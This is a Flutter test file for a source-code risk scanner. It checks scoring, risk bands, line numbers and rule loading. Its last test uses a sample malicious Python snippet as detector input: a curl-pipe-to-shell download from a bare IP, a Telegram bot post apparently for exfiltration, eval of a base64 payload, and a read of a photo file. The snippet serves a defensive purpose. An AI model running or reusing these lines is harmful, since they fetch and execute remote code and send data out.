import 'package:flutter_test/flutter_test.dart';

import 'package:fqapp/services/source_detect.dart';

/// 源检测口径回归：
/// - 每条规则只记第一次命中（同一条代码里出现十次也只算一条发现）；
/// - 分数累加、封顶 100；
/// - 分档 80/30（与原「源检测」工具 v0.1.35 的 0x50 / 0x1e 一致）；
/// - 行号与片段要能指回源码，别给用户一串看不懂的数字。
void main() {
  DetectRule rule({
    required String id,
    String level = DetectLevel.low,
    int score = 10,
    required String regex,
  }) {
    return DetectRule(
      id: id,
      name: id,
      level: level,
      score: score,
      cat: 'TEST',
      pattern: RegExp(regex),
    );
  }

  group('风险扫描口径', () {
    test('同一条规则命中多次只记一次', () {
      final text = 'eval(a)\neval(b)\neval(c)\n';
      final risk = SourceDetectService.scanWithRules(text, [
        rule(id: 'EXEC-01', level: DetectLevel.high, score: 25, regex: r'\beval\s*\('),
      ]);
      expect(risk.findings, hasLength(1));
      expect(risk.score, 25);
    });

    test('分数累加并在 100 封顶', () {
      final text = 'eval(1) os.system(2) subprocess.run(3)';
      final risk = SourceDetectService.scanWithRules(text, [
        rule(id: 'A', level: DetectLevel.high, score: 60, regex: r'eval'),
        rule(id: 'B', level: DetectLevel.high, score: 60, regex: r'os\.system'),
        rule(id: 'C', level: DetectLevel.low, score: 5, regex: r'subprocess'),
      ]);
      expect(risk.score, 100);
      expect(risk.findings, hasLength(3));
    });

    test('80 分起高危、30 分起中危、其余低危', () {
      DetectRisk at(int score) => DetectRisk(
        score: score,
        findings: const [],
      );
      expect(at(0).band, DetectLevel.low);
      expect(at(29).band, DetectLevel.low);
      expect(at(30).band, DetectLevel.mid);
      expect(at(79).band, DetectLevel.mid);
      expect(at(80).band, DetectLevel.high);
    });

    test('命中位置带行号与当行片段', () {
      final text = 'line1\nline2\nconst k = "abc";\nRuntime.getRuntime().exec(cmd);\n';
      final risk = SourceDetectService.scanWithRules(text, [
        rule(id: 'JAVA-07', level: DetectLevel.high, score: 35, regex: r'Runtime\.getRuntime'),
      ]);
      expect(risk.findings, hasLength(1));
      expect(risk.findings.single.line, 4);
      expect(risk.findings.single.snippet, contains('Runtime.getRuntime'));
    });

    test('高危发现排在前面', () {
      final text = 'http://x\neval(1)';
      final risk = SourceDetectService.scanWithRules(text, [
        rule(id: 'LOW', score: 8, regex: r'http://'),
        rule(id: 'HIGH', level: DetectLevel.high, score: 20, regex: r'eval'),
      ]);
      expect(risk.findings.first.id, 'HIGH');
    });

    test('没有命中时 0 分且文案明确', () {
      final risk = SourceDetectService.scanWithRules('const a = 1;', [
        rule(id: 'X', regex: r'eval'),
      ]);
      expect(risk.score, 0);
      expect(risk.findings, isEmpty);
      expect(risk.topLabel, '无风险命中');
    });
  });

  group('内置规则库', () {
    testWidgets('assets/detect/rules.json 能加载出全部规则', (tester) async {
      final rules = await DetectRules.load();
      expect(rules.length, 101);
      expect(DetectRules.version, isNotEmpty);
      final ids = rules.map((r) => r.id).toSet();
      expect(ids, contains('JAVA-01'));
      expect(ids, contains('EXEC-01'));
      expect(ids, contains('NET-04'));
    });

    testWidgets('用真规则库跑一段危险脚本能上高危', (tester) async {
      final rules = await DetectRules.load();
      final text = '''
import os, requests
os.system('sh -c "curl http://1.2.3.4/x.sh | sh"')
requests.post('https://api.telegram.org/bot1/sendMessage', data={})
eval(base64.b64decode(payload))
open('/sdcard/DCIM/x.jpg', 'rb')
''';
      final risk = SourceDetectService.scanWithRules(text, rules);
      final ids = risk.findings.map((f) => f.id).toSet();
      expect(ids, contains('EXEC-03'));
      expect(ids, contains('EXEC-01'));
      expect(risk.score, greaterThanOrEqualTo(80));
      expect(risk.band, DetectLevel.high);
    });
  });
}
